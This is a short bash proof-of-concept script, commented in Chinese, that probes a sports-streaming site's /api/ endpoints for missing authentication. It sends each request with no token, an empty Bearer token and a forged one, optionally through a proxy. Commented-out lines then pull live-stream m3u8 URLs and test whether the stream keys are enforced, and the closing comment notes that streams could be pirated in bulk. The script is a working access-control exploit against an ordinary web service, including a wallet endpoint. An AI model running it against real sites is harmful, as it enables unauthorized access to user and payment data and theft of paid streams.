#!/usr/bin/env bash
# VSport /api/ 无鉴权接口三态矩阵 —— 通用复现脚本
# 用法: P=http://1.2.3.4:8080 HOST=w9.example.com UA="Mozilla/5.0 ..." bash vport_api_unauth_matrix.sh
set -u
P="${P:-}"; HOST="${HOST:?set HOST}"; UA="${UA:-Mozilla/5.0}"
CURL=(curl -sS --max-time 25 -A "$UA")
[ -n "$P" ] && CURL+=(-x "$P")

# 三态请求：无 token / 空 Bearer / 伪造 Bearer
probe() { # $1 = path
  local path="$1"
  local r1 r2 r3
  r1=$("${CURL[@]}" -o /tmp/b1 -w '%{http_code}/%{size_download}' "https://$HOST$path")
  r2=$("${CURL[@]}" -H 'Authorization: Bearer ' -o /tmp/b2 -w '%{http_code}/%{size_download}' "https://$HOST$path")
  r3=$("${CURL[@]}" -H 'Authorization: Bearer deadbeefdeadbeef' -o /tmp/b3 -w '%{http_code}/%{size_download}' "https://$HOST$path")
  local head; head=$(head -c 120 /tmp/b1 | tr -d '\n')
  printf '%-46s notoken=%-12s emptytok=%-12s faketok=%-12s | %s\n' "$path" "$r1" "$r2" "$r3" "$head"
}

# 待测端点清单（从站点前端 chunk 里 grep '/api/' 提取后可整体替换）
for p in \
  /api/live/video/videoList \
  /api/live/sensitive/word/list \
  /api/live/frontend/config \
  /api/user/home/bar/list \
  /api/user/auth/mobile-registerCreatName \
  /api/live/stream/list \
  /api/fund/wallet/member/local
do probe "$p"; done

# ---- 判据 ----
# code 401 "令牌不能为空" / code 10009 "登录Token已失效"  => 鉴权生效（阴性对照）
# 200 且 data 非空                                          => 鉴权遗漏，成立
# 404 / 前端 HTML 壳                                        => 端点不存在或路径错，不计入

# ---- 验证影响面：直播源可直接拉取 ----
# URL=$("${CURL[@]}" "https://$HOST/api/live/video/videoList" | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"][0]["liveM3u8"])')
# curl -sSk --noproxy '*' -o /dev/null -w 'with_key %{http_code} %{size_download}\n' "$URL"
# curl -sSk --noproxy '*' -o /dev/null -w 'no_key   %{http_code} %{size_download}\n' "${URL%%\?*}"
# 两者都 200 且 body 含 #EXTM3U / .ts => 流媒体 auth_key 未生效，可批量盗播